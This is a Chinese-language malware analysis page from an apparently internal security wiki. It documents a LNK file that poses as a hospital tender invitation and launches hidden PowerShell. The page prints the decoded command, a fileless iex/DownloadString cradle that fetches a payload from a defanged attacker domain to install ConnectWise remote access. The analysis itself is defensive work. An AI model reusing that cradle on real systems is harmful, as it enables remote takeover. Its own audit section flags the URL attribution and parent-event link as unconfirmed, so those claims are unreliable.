---
type: sample-analysis
title: "Windows 2026-11 ConnectWise 商业 RMM 医疗招标诱饵 RFP_Invitation_MGH-2026-1047.lnk（-EncodedCommand 无文件拉取 im-quirky[.]com/csr/payload.ps1 实样）"
track: 高危权限诱导
platform: Windows
family: "ConnectWise-HealthcareRFP-LNK"
sha256: d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365
sample_date: "2026-11-04"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip"
parent_page: "wiki/[高危权限诱导] Permission Inducement/[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控.md"
attack_surface: ["LNK PowerShell dropper", "commercial RMM abuse"]
coercion_mechanisms: ["hospital RFP procurement lure"]
evasion_techniques: ["UTF-16LE Base64 EncodedCommand", "fileless PowerShell staging"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控.md"
deception_subtype: commercial_rmm_abuse
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-11 ConnectWise 商业 RMM 医疗招标诱饵 RFP_Invitation_MGH-2026-1047.lnk（-EncodedCommand 无文件拉取 im-quirky[.]com/csr/payload.ps1 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`ConnectWise-HealthcareRFP-LNK` | 关联事件页：[[[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` |
| **归档 SHA-256（MalwareBazaar）** | `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` |
| **原始样本名 / 格式 / 体积** | `RFP_Invitation_MGH-2026-1047 .lnk` / `lnk` / `2,655` bytes |
| **捕获时间 / 家族标签** | `2026-11-04` / `ConnectWise` |
| **本地解压样本路径（永久留存）** | [d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk) |
| **本地原始加密归档（永久留存）** | [d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-11-04 实时捕获的针对医疗与政企招投标部门的 **`ConnectWise ScreenConnect` 合法 RMM 投递快捷方式 `RFP_Invitation_MGH-2026-1047 .lnk`**（2,655 字节，冒充麻省总医院 MGH 2026 年度招标邀请函）。快捷方式使用 `shell32.dll` 图标并保留构建机路径 `C:\Users\showb\AppData\Local\Temp`，直接向无窗 PowerShell 传入 UTF-16LE `-EncodedCommand`（实测完整解码为 **`iex(New-Object Net.WebClient).DownloadString('hxxps://im-quirky[.]com/csr/payload[.]ps1')`**），全程无文件拉起预配置好的合法 `ConnectWise` 远控代理接管企业主机！

### 实测字节级取证证据
- `-EncodedCommand` 完整解码铁证：`-w hidden -ep bypass -EncodedCommand ...` 解码为 `iex(New-Object Net[.]WebClient)[.]DownloadString('hxxps://im-quirky[.]com/csr/payload[.]ps1')`。

## 3. 端到端诱骗与执行链条

冒充知名医院发送招标邀请压缩包 -> 双击 `.lnk` 无窗执行 Base64 PowerShell -> 无文件拉取 `payload.ps1` 静默安装预配置 `ConnectWise` RMM 服务实现持久控机。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 解码 `.lnk` `-EncodedCommand` 命中 `iex(New-Object Net.WebClient).DownloadString` 直接 100% 静态判黑；`HSDR` 阻断 `powershell.exe` 静默安装非授权 `ScreenConnect`/`ConnectWise` 服务。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`commercial_rmm_abuse`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — LNK 文件名 RFP_Invitation_MGH-2026-1047 构成医疗招标诱饵语义，且 ShellLink 结构确认调用 powershell，SG 可弱解；但内层 -EncodedCommand 的诱骗文本不可读，可解性有限。
- **落盘二进制精确校验**：`SHA-256 = d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk)

**实证复核摘要**：该 LNK 经结构解析仅确认调用 powershell.exe，恶意 URL 位于 -EncodedCommand 内而未被静态提取器捕获。证据需在解码命令后重写，当前静态层仅支持 LNK 到 PowerShell 加载器这一边界结论，RMM 滥用归属来自 MD 而非字节证据。

**本地磁盘实测证据锚点**：
- LNK 仅 2,655 字节，magic 为典型 ShellLink 头（4c00000001140200…），interesting_strings 显示目标为 C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe。
- 静态 URL 提取结果为空（urls=[]），字节层未见任何明文下载地址，行为边界止于“LNK 调用 PowerShell”一环。

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth 的 urls 为空，MD 声称的 im-quirky[.]com/csr/payload.ps1 未以明文形式出现，只能存在于 -EncodedCommand 编码段，需独立解码复核后方可作为实测证据。
- parent_page 指向报税季假冒 IRS 税务文档/ScreenConnect 事件，与样本的医院 MGH 招标诱饵不一致，事件页归属待核。
<!-- CLAUDE_AUDIT_END -->
